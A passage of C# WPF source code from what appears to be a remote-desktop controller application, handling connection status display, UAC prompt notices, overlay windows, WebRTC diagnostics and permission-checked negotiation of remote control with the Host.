                await Task.Delay(TimeSpan.FromSeconds(5));
            }
        }
    }

    private static bool IsHostUpdatingOrReconnecting(string? message) =>
        !string.IsNullOrWhiteSpace(message)
        && (message.Contains("offline", StringComparison.OrdinalIgnoreCase)
            || message.Contains("asleep", StringComparison.OrdinalIgnoreCase)
            || message.Contains("unreachable", StringComparison.OrdinalIgnoreCase)
            || message.Contains("restarting", StringComparison.OrdinalIgnoreCase)
            || message.Contains("reconnects automatically", StringComparison.OrdinalIgnoreCase));

    private static bool IsThisMachine(DeviceDto device)
    {
        if (string.IsNullOrWhiteSpace(device.MachineHardwareId))
            return false;
        try
        {
            return string.Equals(
                device.MachineHardwareId.Trim(),
                WindowsAclSecurity.GetHashedMachineHardwareId(),
                StringComparison.OrdinalIgnoreCase);
        }
        catch
        {
            return false;
        }
    }

    private static bool IsLoopbackHost(DeviceDto device)
    {
        if (string.IsNullOrWhiteSpace(device.MachineHardwareId))
            return false;

        try
        {
            return string.Equals(
                device.MachineHardwareId.Trim(),
                WindowsAclSecurity.GetHashedMachineHardwareId(),
                StringComparison.OrdinalIgnoreCase);
        }
        catch
        {
            return false;
        }
    }

    private void UpdateActiveSessionIndicator()
    {
        if (ActiveSessionIndicator is null)
            return;

        // The header lamp must reflect this Controller's own live session only. Counting every
        // administrator-visible session kept it blinking after a local disconnect.
        // A sleeping/offline Host keeps the recovery session alive, but there is no live
        // media to advertise, so the lamp must disappear instead of blinking forever.
        var active = _activeSessionId is not null && !_hostUnavailable;
        if (!active)
        {
            ActiveSessionIndicator.BeginAnimation(UIElement.OpacityProperty, null);
            ActiveSessionIndicator.Opacity = 1;
            ActiveSessionIndicator.Visibility = Visibility.Collapsed;
            return;
        }

        // Green: live WebRTC media is connected. Yellow: connecting/reconnecting or
        // preview-only recovery. No light at all when no session is active.
        var recentRenderedFrame = _lastRenderedFrameUtc != DateTime.MinValue
            && DateTime.UtcNow - _lastRenderedFrameUtc < TimeSpan.FromSeconds(3);
        var connected = (_sessionClient.ActiveWebRtcSession is { IsPeerConnected: true }
                && _hasRenderedWebRtcFrame)
            || (_previewFallbackActive && recentRenderedFrame);
        ActiveSessionIndicator.Fill = new System.Windows.Media.SolidColorBrush(
            connected
                ? System.Windows.Media.Color.FromRgb(0x16, 0xA3, 0x4A)
                : System.Windows.Media.Color.FromRgb(0xF5, 0x9E, 0x0B));
        ActiveSessionIndicator.ToolTip = connected
            ? "Connected"
            : "Connecting or reconnecting";
        ActiveSessionIndicator.Visibility = Visibility.Visible;

        // Both the live green and the connecting yellow indicator must blink; the
        // header lamp is an activity signal, not a static badge.
        if (ActiveSessionIndicator.HasAnimatedProperties)
            return;

        var blink = new System.Windows.Media.Animation.DoubleAnimation
        {
            From = 1.0,
            To = 0.28,
            Duration = TimeSpan.FromSeconds(0.85),
            AutoReverse = true,
            RepeatBehavior = System.Windows.Media.Animation.RepeatBehavior.Forever
        };
        ActiveSessionIndicator.BeginAnimation(UIElement.OpacityProperty, blink);
    }

    private void ApplyHostAvailabilitySurface(FriendlyConnectionStatus status)
    {
        var unavailable = status.State is
            FriendlyConnectionState.Idle or
            FriendlyConnectionState.ConnectionFailed or
            FriendlyConnectionState.HostSleeping or
            FriendlyConnectionState.WaitingForWindowsResume or
            FriendlyConnectionState.AccessRevoked or
            FriendlyConnectionState.SessionEnded or
            FriendlyConnectionState.RecoveryCancelled;

        if (!unavailable || _activeSessionId is null)
        {
            // A stale "connected" media diagnostic can arrive while the Host is asleep
            // because the peer connection has not timed out yet. Only a frame actually
            // rendered after the sleep event may clear the unavailable state.
            if (_hostUnavailable
                && status.State == FriendlyConnectionState.Connected
                && _videoRenderer.RenderedFrames <= _hostUnavailableFrameCount)
            {
                return;
            }

            if (_hostUnavailable)
            {
                _hostUnavailable = false;
                UpdateActiveSessionIndicator();
            }
            return;
        }

        if (_hostUnavailable)
            return;

        _hostUnavailable = true;
        _hostUnavailableFrameCount = _videoRenderer.RenderedFrames;
        _lastHostCursor = null;
        _videoRenderer.ClearSurface();
        HideRemoteCursor();
        UpdateActiveSessionIndicator();
    }

    private void UpdateSecurityPromptNotice(CaptureDiagnosticsDto diag)
    {
        var detail = diag.LastError ?? diag.Status ?? string.Empty;
        var secureDesktopFeed = diag.ProviderName.Contains("Winlogon", StringComparison.OrdinalIgnoreCase)
            || detail.Contains("secure desktop", StringComparison.OrdinalIgnoreCase)
            || detail.Contains("security", StringComparison.OrdinalIgnoreCase)
            || detail.Contains("UAC", StringComparison.OrdinalIgnoreCase);
        var securePrompt = _activeSessionId is not null
            && !_hostConfirmedLocked
            && secureDesktopFeed
            && (diag.IsSessionUnavailable || diag.ProviderName.Contains("Winlogon", StringComparison.OrdinalIgnoreCase));

        if (securePrompt)
        {
            if (!_securityPromptNoticeActive)
                _lastBannerKey = string.Empty;
            _securityPromptNoticeActive = true;
            var amber = UiBrushes.FromRgb(0xB4, 0x53, 0x09);
            ConnectionStatusDot.Fill = amber;
            ConnectionStatusHeadlineText.Foreground = amber;
            ConnectionStatusHeadlineText.Text = "WINDOWS SECURITY PROMPT";
            ConnectionStatusDetailText.Text =
                "A UAC or secure-desktop prompt is active on the Host. Click the prompt and use the mouse or keyboard to respond; Disconnect and Exit remain available.";
            return;
        }

        if (_securityPromptNoticeActive)
        {
            _securityPromptNoticeActive = false;
            _lastBannerKey = string.Empty;
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(
                FriendlyConnectionState.Connected, _activeHostDisplayName));
        }
    }

    private void UpdateFriendlyConnectionBanner(FriendlyConnectionStatus status)
    {
        // The secure-prompt warning owns the status strip while UAC/lock UI is on screen.
        if (_securityPromptNoticeActive)
            return;

        ApplyHostAvailabilitySurface(status);

        var bannerKey = $"{status.Headline}|{status.Detail}|{_hasRenderedWebRtcFrame}";
        if (string.Equals(bannerKey, _lastBannerKey, StringComparison.Ordinal))
            return;
        _lastBannerKey = bannerKey;

        ConnectionStatusHeadlineText.Text = status.Headline;
        ConnectionStatusDetailText.Text = status.Detail;

        var text = $"{status.Headline} {status.Detail}".ToLowerInvariant();
        Color accent;
        if (_hasRenderedWebRtcFrame && text.Contains("connected") && !text.Contains("connecting") && !text.Contains("disconnected"))
        {
            accent = Color.FromRgb(0x0E, 0x7A, 0x5C);
        }
        else if (text.Contains("failed") || text.Contains("timed out") || text.Contains("ended") || text.Contains("revoked"))
        {
            accent = Color.FromRgb(0xB9, 0x1C, 0x1C);
        }
        else if (text.Contains("lock") || text.Contains("asleep"))
        {
            accent = Color.FromRgb(0xB4, 0x53, 0x09);
        }
        else if (text.Contains("reconnect") || text.Contains("connecting") || text.Contains("waiting") || text.Contains("negotiat"))
        {
            accent = Color.FromRgb(0xB4, 0x53, 0x09);
        }
        else
        {
            accent = Color.FromRgb(0x42, 0x60, 0x80);
        }

        // The one-line control panel keeps the normal card surface; only the lower
        // status panel carries the state accent so its text stays high-contrast.
        ConnectionStatusPillBorder.Background = (Brush)FindResource("CardBackgroundBrush");
        ConnectionStatusPillBorder.BorderBrush = (Brush)FindResource("CardBorderBrush");
        ConnectionStatusPanel.BorderBrush = new SolidColorBrush(accent);
        ConnectionStatusDot.Fill = new SolidColorBrush(accent);
        ConnectionStatusHeadlineText.Foreground = new SolidColorBrush(accent);
        ConnectionStatusDetailText.Foreground = (Brush)FindResource("MutedTextBrush");
        ConnectionHostIpText.Foreground = (Brush)FindResource("PrimaryBrush");
        PreviewMetaText.Foreground = (Brush)FindResource("TextPrimaryBrush");
    }

    private void MainWindow_Closing(object? sender, System.ComponentModel.CancelEventArgs e)
        => _ = RunUiActionAsync(() => MainWindow_ClosingCoreAsync(sender, e), "MainWindow_Closing");

    private async Task MainWindow_ClosingCoreAsync(object? sender, System.ComponentModel.CancelEventArgs e)
    {
        if (_sessionSwitchHandler is not null)
        {
            try { Microsoft.Win32.SystemEvents.SessionSwitch -= _sessionSwitchHandler; } catch { }
            _sessionSwitchHandler = null;
        }

        if (_closeCompleted)
            return;

        // WPF does not await async event handlers. Cancel the first close, finish the
        // session/media cleanup deterministically, then close for real.
        e.Cancel = true;
        if (_isClosing)
            return;

        _isClosing = true;
        try
        {
            if (_loopbackSession)
                EmergencyReleaseSignal.Trigger();
            _liveStatusTimer?.Stop();
            _updatePollTimer?.Stop();
            _diagnosticsPollCts?.Cancel();
            StopInputHeartbeat();
            _moveFlushTimer?.Stop();
            CancelControlPolicyWait();
            ReleaseViewportMouseCapture();
            _shortcutMonitor?.Dispose();
            _remoteFloatingWindow?.Close();
            _remoteFullScreenWindow?.Close();
            _activeCameraWindow?.Close();
            await StopRemoteControlAsync(sendReleaseAll: true, "LEO ACCESS window closing", releasePrivacy: true);
            if (_activeSessionId is Guid closingSessionId)
            {
                try { await _sessionClient.TerminateSessionAsync(closingSessionId).WaitAsync(TimeSpan.FromSeconds(5)); } catch { }
            }
            await _testHostManager.DisposeAsync();
            LockFilesForSessionEnd();
            _fileProtection.LockAll();
            _fileProtection.Dispose();
            _videoRenderer.Dispose();
            _injectedInput.Dispose();
            await _sessionClient.DisposeAsync();
        }
        finally
        {
            _closeCompleted = true;
            if (!Dispatcher.HasShutdownStarted && !Dispatcher.HasShutdownFinished)
                _ = Dispatcher.BeginInvoke(new Action(Close), System.Windows.Threading.DispatcherPriority.Background);
        }
    }

    private void MainWindow_StateChanged(object? sender, EventArgs e)
    {
        if (_isClosing)
            return;

        if (WindowState == WindowState.Minimized)
        {
            if (_activeSessionId is not null)
                _ = MuteRemoteAudioAndMicrophoneForMinimizeAsync();

            if (_activeCameraWindow is not null)
            {
                _activeCameraWindow.SetFloating(true);
                _activeCameraWindow.Topmost = true;
                if (_activeCameraWindow.Owner is not null)
                    _activeCameraWindow.Owner = null;
            }

            ApplyMinimizedShortcutScope();
            if (_activeSessionId is null || _remoteFullScreenWindow is not null)
                return;
            if (_remoteFloatingWindow is null || !_remoteFloatingWindow.IsVisible)
            {
                var floating = new RemoteOverlayWindow(_videoRenderer, this, fullScreen: false, _overlayToolbarOffset);
                _remoteFloatingWindow = floating;
                floating.Closed += (_, _) =>
                {
                    if (ReferenceEquals(_remoteFloatingWindow, floating))
                        _remoteFloatingWindow = null;
                };
                floating.ToolbarOffsetChanged += offset => _overlayToolbarOffset = offset;
                ApplyOverlayShortcuts();
                floating.Closed += (_, _) =>
                {
                    UpdateRemoteShortcutScope();
                    ApplyMinimizedShortcutScope();
                };
            WireRemoteOverlayInput(floating);
                floating.Show();
                floating.SetMinimizedMode(true);
                ApplyMinimizedShortcutScope();
                UpdateRemoteShortcutScope();
                UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
                floating.FocusContent();
            }
        }
        else if (_remoteFloatingWindow is not null)
        {
            _shortcutMonitor?.SetMinimizedMode(false);
            _remoteFloatingWindow.SetMinimizedMode(false);
            _remoteFloatingWindow.Close();
            _remoteFloatingWindow = null;
            if (_activeCameraWindow is not null)
            {
                // The camera stays independently floating and topmost until explicitly closed,
                // even after the main window is restored.
                _activeCameraWindow.SetFloating(true);
                _activeCameraWindow.Owner = null;
                _activeCameraWindow.Topmost = true;
            }
        }
        else
        {
            _shortcutMonitor?.SetMinimizedMode(false);
        }
    }


    private async Task MuteRemoteAudioAndMicrophoneForMinimizeAsync()
    {
        if (_activeSessionId is not Guid sid)
            return;

        try
        {
            if (_sessionClient.RemoteMicrophoneEnabled)
                await _sessionClient.SetRemoteMicrophoneEnabledAsync(false);
        }
        catch
        {
            // Best-effort: the button state below still reflects the forced mute.
        }
        UpdateMicrophoneButton(false);

        try
        {
            await _sessionClient.SetRemoteAudioPlaybackAsync(false);
        }
        catch
        {
        }
        _remoteAudioEnabled = false;
        if (_loopbackSession)
            _loopbackAudioPlaybackMuted = true;

        try
        {
            await _sessionClient.SetRemoteAudioEnabledAsync(
                sid,
                enabled: false,
                _remoteControlActive,
                _controlMode,
                _privacyScreenEnabled);
        }
        catch
        {
        }

        UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
    }

    private static IntPtr WindowHandle(Window? window)
    {
        if (window is null)
            return IntPtr.Zero;
        try
        {
            return new WindowInteropHelper(window).Handle;
        }
        catch
        {
            return IntPtr.Zero;
        }
    }

    private void ApplyMinimizedShortcutScope()
    {
        if (WindowState != WindowState.Minimized)
        {
            _shortcutMonitor?.SetMinimizedMode(false);
            return;
        }

        var handles = new List<IntPtr>();
        if (_remoteFloatingWindow is { IsVisible: true })
            handles.Add(WindowHandle(_remoteFloatingWindow));
        if (_activeCameraWindow is { IsVisible: true })
            handles.Add(WindowHandle(_activeCameraWindow));
        _shortcutMonitor?.SetMinimizedMode(true, handles.ToArray());
    }

    private void ViewportMinimizeButton_Click(object sender, RoutedEventArgs e)
    {
        if (_remoteFullScreenWindow is not null)
        {
            _remoteFullScreenWindow.Close();
            _remoteFullScreenWindow = null;
            return;
        }

        if (_remoteFloatingWindow is not null)
        {
            _remoteFloatingWindow.Close();
            _remoteFloatingWindow = null;
            WindowState = WindowState.Normal;
            Activate();
            return;
        }

        WindowState = WindowState.Minimized;
    }

    private void ViewportExpandButton_Click(object sender, RoutedEventArgs e) =>
        OpenFullScreenRemoteViewer();

    private void OpenFullScreenRemoteViewer()
    {
        if (_remoteFullScreenWindow is { } existing)
        {
            existing.Activate();
            existing.FocusContent();
            return;
        }

        if (WindowState == WindowState.Minimized)
            WindowState = WindowState.Normal;
        _remoteFullScreenWindow = new RemoteOverlayWindow(_videoRenderer, this, fullScreen: true, _overlayToolbarOffset)
        {
            Owner = this
        };
        _remoteFullScreenWindow.Closed += (_, _) =>
        {
            _remoteFullScreenWindow = null;
            UpdateRemoteShortcutScope();
        };
        _remoteFullScreenWindow.ToolbarOffsetChanged += offset => _overlayToolbarOffset = offset;
        ApplyOverlayShortcuts();
        UpdateRemoteShortcutScope();
        WireRemoteOverlayInput(_remoteFullScreenWindow);
        _remoteFullScreenWindow.Show();
        _remoteFullScreenWindow.Activate();
        UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
        _remoteFullScreenWindow.FocusContent();
    }

    private void ViewportExitButton_Click(object sender, RoutedEventArgs e)
    {
        _autoInputPointerInside = false;
        _autoInputBlocked = false;
        _ = StopRemoteControlAsync(sendReleaseAll: true, "Exited the Remote Screen", silent: true);
        _remoteFullScreenWindow?.Close();
        _remoteFullScreenWindow = null;
        _remoteFloatingWindow?.Close();
        _remoteFloatingWindow = null;
        // Leaving the Remote Screen page must not end the Host session.
        NavigateToSection(AdminNavSection.Overview);
    }

    private void ApplyHostCursor(HostCursorPositionDto cursor)
    {
        // The Host cursor is composited into the captured frame. Keep telemetry for the
        // local-cursor hiding policy and diagnostics; no synthetic on-screen pointer.
        _lastHostCursor = cursor;
        _hostCursorDiagnostic = $"{cursor.NormalizedX:F3},{cursor.NormalizedY:F3} vis={cursor.Visible} session={cursor.SessionId.ToString()[..8]} captured={cursor.CapturedAtUtc:HH:mm:ss} physical={cursor.LastPhysicalInputUtc:HH:mm:ss}";
        UpdateControllerCursorFromCurrentPointer();
        SyncDetachedOverlayCursorPolicy();
    }

    private bool IsHostPointerLive(HostCursorPositionDto? cursor) =>
        cursor is not null
        && _activeSessionId is Guid sessionId
        && cursor.SessionId == sessionId;

    private void RepositionHostCursor()
    {
        // The Host cursor is part of the captured frame. Re-evaluate whether the local system
        // pointer is over rendered video after a resize/layout change, and start/stop input from
        // that transition so automatic control survives window and video-size changes. A detached
        // viewer owns the pointer state while it is open; the main surface must not stop it.
        if (RemoteVideoImage is null)
            return;
        if (HasDetachedRemoteViewer())
            return;
        if (!RemoteVideoImage.IsMouseOver)
        {
            SetRemoteVideoPointerInside(false);
            return;
        }

        var position = Mouse.GetPosition(RemoteVideoImage);
        var inside = MapViewportToNormalized(position).IsInsideVideoArea;
        UpdateControllerCursor(position, inside);
        SetRemoteVideoPointerInside(inside);
    }

    private void HideRemoteCursor()
    {
        // Local pointer state only. The red Host pointer stays visible for the whole active
        // session even when remote control pauses (for example when the pointer leaves video).
        if (ViewportBorder is not null)
            ViewportBorder.Cursor = Cursors.Arrow;
        if (RemoteVideoImage is not null)
            RemoteVideoImage.Cursor = Cursors.Arrow;
    }

    private void RemoteVideoImage_SizeChanged(object sender, SizeChangedEventArgs e) => RepositionHostCursor();

    private void ViewportBorder_MouseLeave(object sender, System.Windows.Input.MouseEventArgs e)
    {
        if (ViewportBorder.IsMouseCaptured)
            return;

        ViewportBorder.Cursor = Cursors.Arrow;
        RemoteVideoImage.Cursor = Cursors.Arrow;
        if (!HasDetachedRemoteViewer())
            SetRemoteVideoPointerInside(false);
    }

    private void UpdateDiagnosticsHud(ControllerMediaDiagnosticsSnapshot snapshot)
    {
        if (_sessionClient.ActiveSessionId is not Guid activeId || snapshot.SessionId != activeId || snapshot.SessionId != _activeSessionId)
            return;

        if (!_sessionClient.IsRecovering)
        {
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromMediaDiagnostics(snapshot, _activeHostDisplayName));
        }

        var verifiedLabel = snapshot.EndToEndMediaVerified ? "Verified (Rendered)" : "Awaiting Rendered Frame";
        HudHeaderText.Text = $"WebRTC {snapshot.ConnectionState} | End-to-End Media: {verifiedLabel}";

        var isAdmin = _adminVm.IsAdmin;
        var candDisplay = ControllerAdminViewModel.FormatTransportCandidateSummary(snapshot, includeRelayAddress: isAdmin);
        HudTransportText.Text = $"Connection Mode: {candDisplay} | Policy: {snapshot.IcePolicy}";

        var resText = snapshot.VideoWidth > 0 && snapshot.VideoHeight > 0
            ? $"{snapshot.VideoWidth}x{snapshot.VideoHeight}"
            : "Unmeasured";
        if (snapshot.VideoWidth > 0 && snapshot.VideoHeight > 0)
        {
            _remoteVideoWidth = snapshot.VideoWidth;
            _remoteVideoHeight = snapshot.VideoHeight;
        }
        HudVideoText.Text =
            $"Capture: {(_lastCaptureDiag is { } capture ? $"{capture.Width}x{capture.Height} @ {capture.ActualFps:F1} fps" : "Unmeasured")} | Stream: {resText} | Dec FPS: {snapshot.DecodedFps:F1} | Rend FPS: {snapshot.RenderedFps:F1} | Bitrate: {snapshot.EstimatedBitrateKbps:F1} kbps";

        var decodeMsText = snapshot.DecodeProcessingMs is double ms ? $"{ms:F1} ms" : "Unmeasured";
        var latencyText = snapshot.EndToEndLatencyMs is double e2e ? $"{e2e:F1} ms" : "Unmeasured (no synced clock)";
        var lossText = snapshot.MeasuredPacketLossPercent is double loss ? $"{loss:F1}%" : "Unavailable";
        HudFrameCountersText.Text =
            $"Frames (Recv/Dec/Rend/LocalDrops): {snapshot.RtpFramesReceived} / {snapshot.FramesDecoded} / {snapshot.FramesRendered} / {snapshot.FramesDropped} | Decode: {decodeMsText} | Net Loss: {lossText} | E2E: {latencyText}";

        var targetProfile = snapshot.ConfiguredTargetWidth is int tw && snapshot.ConfiguredTargetHeight is int th
            ? $"Configured Target {tw}x{th}@{snapshot.ConfiguredTargetFps ?? 15}fps ({snapshot.ConfiguredTargetBitrateKbps ?? 0} kbps, Q{snapshot.QuantizerIndex ?? 0})"
            : "Adaptive Target: Unreported";
        var rttText = snapshot.MeasuredRttMs is double rtt ? $"{rtt:F1} ms" : "Unavailable";
        var reasonText = string.IsNullOrWhiteSpace(snapshot.AdaptationReason) ? "Initial" : snapshot.AdaptationReason;
        HudAdaptationText.Text =
            $"{targetProfile} | Measured RTT: {rttText} | Restarts/Reconnects: {snapshot.IceRestartCount}/{snapshot.ReconnectAttemptCount} | {reasonText}";

        var deskState = _lastInputDiag is { } d
            ? (d.InputDesktopAccessible && !d.IsSessionLocked ? $"Ready (Inj={d.InjectedEvents}, Rej={d.RejectedEvents})" : $"Blocked ({d.LastError ?? d.Status})")
            : "Unchecked";
        HudAudioControlText.Text =
            $"Audio ({snapshot.AudioCodecName}): {snapshot.AudioStatus} (Recv={snapshot.AudioFramesReceived}/Play={snapshot.AudioFramesPlayed}/Lost={snapshot.AudioPacketsLost}) | Control: {(_remoteControlActive ? "ACTIVE" : "Stopped")} | Desktop Input: {deskState} | HostCursor: {_hostCursorDiagnostic} | CapturedCursor: embedded | vp={ViewportBorder.ActualWidth:F0}x{ViewportBorder.ActualHeight:F0} img={RemoteVideoImage.ActualWidth:F0}x{RemoteVideoImage.ActualHeight:F0} src={_remoteVideoWidth}x{_remoteVideoHeight}";

        var safeLastError = string.IsNullOrWhiteSpace(snapshot.LastError)
            ? null
            : (isAdmin ? snapshot.LastError : AuditSecretRedactor.RedactIpAddresses(AuditSecretRedactor.Sanitize(snapshot.LastError)));
        // The lower status strip already shows the single authoritative connection state.
        PreviewMetaText.Text = string.Empty;
    }

    private void ResetDiagnosticsHud(string status)
    {
        HudHeaderText.Text = $"WebRTC Diagnostics HUD — {status}";
        HudTransportText.Text = "ICE Candidate: Unknown (not connected) | Policy: —";
        HudVideoText.Text = "Resolution: — | Dec FPS: 0.0 | Rend FPS: 0.0 | Bitrate: 0 kbps";
        HudFrameCountersText.Text = "Frames (Recv/Dec/Rend/Drop): 0 / 0 / 0 / 0 | Decode: Unmeasured | E2E Latency: Unmeasured";
        HudAdaptationText.Text = "Adaptive Target: Unavailable | Measured RTT: Unavailable | Loss: Unavailable | Restarts/Reconnects: 0/0";
        HudAudioControlText.Text = "Audio (Opus): Disabled (0/0) | Control: Off | Desktop Input: Unchecked";
            }

    private void IceRestartButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => IceRestartButton_ClickCoreAsync(sender, e), "IceRestartButton_Click");

    private async Task IceRestartButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (_activeSessionId is not Guid sid)
            return;

        try
        {
            IceRestartButton.IsEnabled = false;
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(FriendlyConnectionState.Reconnecting, _activeHostDisplayName));
            SetActivityStatus("Reconnecting cleanly...");
            var recovered = await _sessionClient.RetryReconnectNowAsync();
            SetActivityStatus(recovered
                ? "Reconnect signal sent."
                : "Reconnect stopped or session ended.");
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
        finally
        {
            if (!_isClosing && _activeSessionId == sid)
                IceRestartButton.IsEnabled = true;
        }
    }


    private void ToggleHudButton_Click(object sender, RoutedEventArgs e)
    {
        _hudVisible = !_hudVisible;
        DiagnosticsHudPanel.Visibility = _hudVisible ? Visibility.Visible : Visibility.Collapsed;
        ToggleHudButton.Content = _hudVisible ? "Diagnostics: On" : "Diagnostics: Off";
    }

    private void DisconnectSessionButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(async () => await DisconnectActiveSessionAsync(), "DisconnectSessionButton_Click");


    private bool HasDetachedRemoteViewer() =>
        _remoteFullScreenWindow is { IsVisible: true }
        || _remoteFloatingWindow is { IsVisible: true };

    private void SetRemoteVideoPointerInside(bool inside)
    {
        if (_autoInputPointerInside == inside)
        {
            if (inside && !_remoteControlActive && !_autoInputBlocked)
                _ = EnsureAutoRemoteInputActiveAsync();
            return;
        }

        _autoInputPointerInside = inside;
        if (inside)
        {
            _autoInputBlocked = false;
            _ = EnsureAutoRemoteInputActiveAsync();
        }
        else
        {
            if (!_explicitPolicyTransitionInFlight && !_controlModeChanging)
            {
                Interlocked.Increment(ref _controlStateEpoch);
                CancelControlPolicyWait();
            }
            // Leave Exclusive Control active until the user releases it (toggle/Alt+X).
            if (_controlMode != ControlMode.Exclusive
                && !_explicitPolicyTransitionInFlight
                && !_controlModeChanging)
                _ = StopRemoteControlAsync(
                    sendReleaseAll: true,
                    "Pointer left the remote video",
                    silent: true);
        }
    }

    private Task EnsureAutoRemoteInputActiveAsync()
    {
        if (_controlMode == ControlMode.ViewOnly)
            return Task.CompletedTask;
        if (_autoInputStartTask is { IsCompleted: false } inFlight)
            return inFlight;

        var task = StartAutoRemoteInputCoreAsync();
        _autoInputStartTask = task;
        return task;
    }

    private async Task StartAutoRemoteInputCoreAsync()
    {
        if (!_autoInputPointerInside
            || _autoInputBlocked
            || _remoteControlActive
            || _activeSessionId is null)
        {
            return;
        }

        var (started, blocked) = await StartRemoteControlCoreAsync(requirePointerInside: true);
        if (!started)
        {
            if (blocked)
                _autoInputBlocked = true;
            return;
        }

        // The pointer may have left the video while the Host was confirming the policy.
        if (!_autoInputPointerInside || _activeSessionId is null)
        {
            await StopRemoteControlAsync(
                sendReleaseAll: true,
                "Pointer left the remote video",
                silent: true);
        }
    }

    private async Task<bool> StartRemoteControlAsync()
    {
        var (started, _) = await StartRemoteControlCoreAsync(requirePointerInside: false);
        return started;
    }

    private async Task<(bool Started, bool Blocked)> StartRemoteControlCoreAsync(bool requirePointerInside)
    {
        if (_controlMode == ControlMode.ViewOnly)
            return (false, true);
        await _controlTransitionLock.WaitAsync();
        try
        {
            if (requirePointerInside && (!_autoInputPointerInside || _autoInputBlocked))
                return (false, false);

            if (_activeSessionId is not Guid sid)
                return (false, false);

            if (_remoteControlActive)
                return (true, false);

            var perms = _sessionClient.ActiveSessionPermissions;
            if (!perms.HasFlag(DevicePermission.ControlMouse) && !perms.HasFlag(DevicePermission.ControlKeyboard))
                return (false, true);

            var entryEpoch = Interlocked.Increment(ref _controlStateEpoch);
            var requestedMode = _controlMode;
            var requestedPrivacy = _privacyScreenEnabled || _preferredPrivacyScreenEnabled;
            _controlModeChanging = true;
            try
            {
                var ack = await SendAndAwaitControlPolicyAsync(sid, controlActive: true, requestedMode, requestedPrivacy, TimeSpan.FromSeconds(6));
                if (ack is null)
                {
                    if ((requirePointerInside && !_autoInputPointerInside)
                        || _activeSessionId != sid
                        || Interlocked.Read(ref _controlStateEpoch) != entryEpoch)
                    {
                        return (false, false);
                    }

                    return (false, true);
                }

                if (!ack.ControlActive)
                {
                    SetActivityStatus(ack.Error is { Length: > 0 } error
                        ? $"Remote input was not confirmed: {AuditSecretRedactor.Sanitize(error)}"
                        : "Remote input was not confirmed by the Host.");
                    return (false, true);
                }

                if ((requirePointerInside && !_autoInputPointerInside)
                    || _activeSessionId != sid
                    || Interlocked.Read(ref _controlStateEpoch) != entryEpoch)
                {
                    try
                    {
                        await _sessionClient.ReportRemoteControlStateAsync(
                            sid,
                            controlActive: false,
                            _remoteAudioEnabled,
                            ControlMode.Shared,
                            privacyScreenEnabled: false);
                    }
                    catch
                    {
                        // Best-effort restore when pointer left mid-negotiation.
                    }
                    return (false, false);
                }

                if (requestedMode == ControlMode.Exclusive && !ack.ExclusiveEnforced)
                {
                    _controlMode = ControlMode.Shared;
                    SetControlModeSelection(ControlMode.Shared);
                    _shortcutMonitor?.SetExclusiveMode(false);
                    UpdateSessionControlButtons(isConnected: true, perms);
                    SetActivityStatus(ack.Error is { Length: > 0 } exclusiveError
                        ? $"Exclusive Control unavailable ({AuditSecretRedactor.Sanitize(exclusiveError)}); continuing in Shared Control."
                        : "Exclusive Control unavailable on this Host; continuing in Shared Control.");
                    try
                    {
                        await _sessionClient.ReportRemoteControlStateAsync(
                            sid,
                            controlActive: true,
                            _remoteAudioEnabled,
                            ControlMode.Shared,
                            privacyScreenEnabled: requestedPrivacy && ack.PrivacyScreenActive,
                            emergencyShortcut: _shortcutMonitor?.CurrentShortcut);
                    }
                    catch
                    {
                        // Best-effort sync of Shared fallback.
                    }
                }
                else
                {
                    _controlMode = requestedMode == ControlMode.Exclusive && ack.ExclusiveEnforced
                        ? ControlMode.Exclusive
                        : ControlMode.Shared;
                    SetControlModeSelection(_controlMode);
                    _shortcutMonitor?.SetExclusiveMode(_controlMode == ControlMode.Exclusive && ack.ExclusiveEnforced);
                }

                _privacyScreenEnabled = requestedPrivacy && ack.PrivacyScreenActive;
                SetPrivacySelection(_privacyScreenEnabled);
                if (requestedPrivacy && !ack.PrivacyScreenActive)
                {
                    SetActivityStatus(ack.Error is { Length: > 0 } privacyError
                        ? $"Privacy Mode unsupported: {AuditSecretRedactor.Sanitize(privacyError)}"
                        : "Privacy Mode is unsupported on this Host. The physical display was not hidden.");
                }

                _remoteControlActive = true;
                _shortcutMonitor?.SetCaptureRemoteKeys(
                    _remoteFullScreenWindow is { IsVisible: true }
                    || _remoteFloatingWindow is { IsVisible: true }
                    || ViewportBorder.IsKeyboardFocusWithin);
                UpdateSessionControlButtons(isConnected: true, perms);
                UpdateControllerCursorFromCurrentPointer();
                if (_lastHostCursor is { } immediateCursor)
                    ApplyHostCursor(immediateCursor);
                StartInputHeartbeat();
                _shortcutMonitor?.SetEnabled(true);

                if (_remoteFullScreenWindow is { IsVisible: true } fullScreenOverlay)
                    fullScreenOverlay.FocusContent();
                else if (_remoteFloatingWindow is { IsVisible: true } floatingOverlay)
                    floatingOverlay.FocusContent();
                else if (IsActive && !IsInteractiveUiControlFocused())
                    ViewportBorder.Focus();

                return (true, false);
            }
            catch (Exception ex)
            {
                _remoteControlActive = false;
                UpdateSessionControlButtons(isConnected: true, perms);
                SetActivityStatus($"Failed starting remote control: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}");
                return (false, true);
            }
            finally
            {
                _controlModeChanging = false;
                if (_activeSessionId is not null)
                    UpdateSessionControlButtons(isConnected: true, perms);
            }
        }
        finally
        {
            _controlTransitionLock.Release();
        }
    }

    private void UpdateMicrophoneButton(bool enabled)
    {
        if (ToggleMicrophoneButton is null)
            return;
        // ON is only truthful while a session is actually live.
        var live = enabled && _activeSessionId is not null;
        MainMicrophoneIcon.IsOn = live;
        ToggleMicrophoneButton.Style = (Style)FindResource(live ? "DangerButtonStyle" : "SecondaryButtonStyle");
        ToggleMicrophoneButton.ToolTip = live
            ? "Mic (ON - sending to Host)"
            : "Mic (OFF - click to send)";
    }

    private void ToggleMicrophoneButton_Click(object sender, RoutedEventArgs e) =>
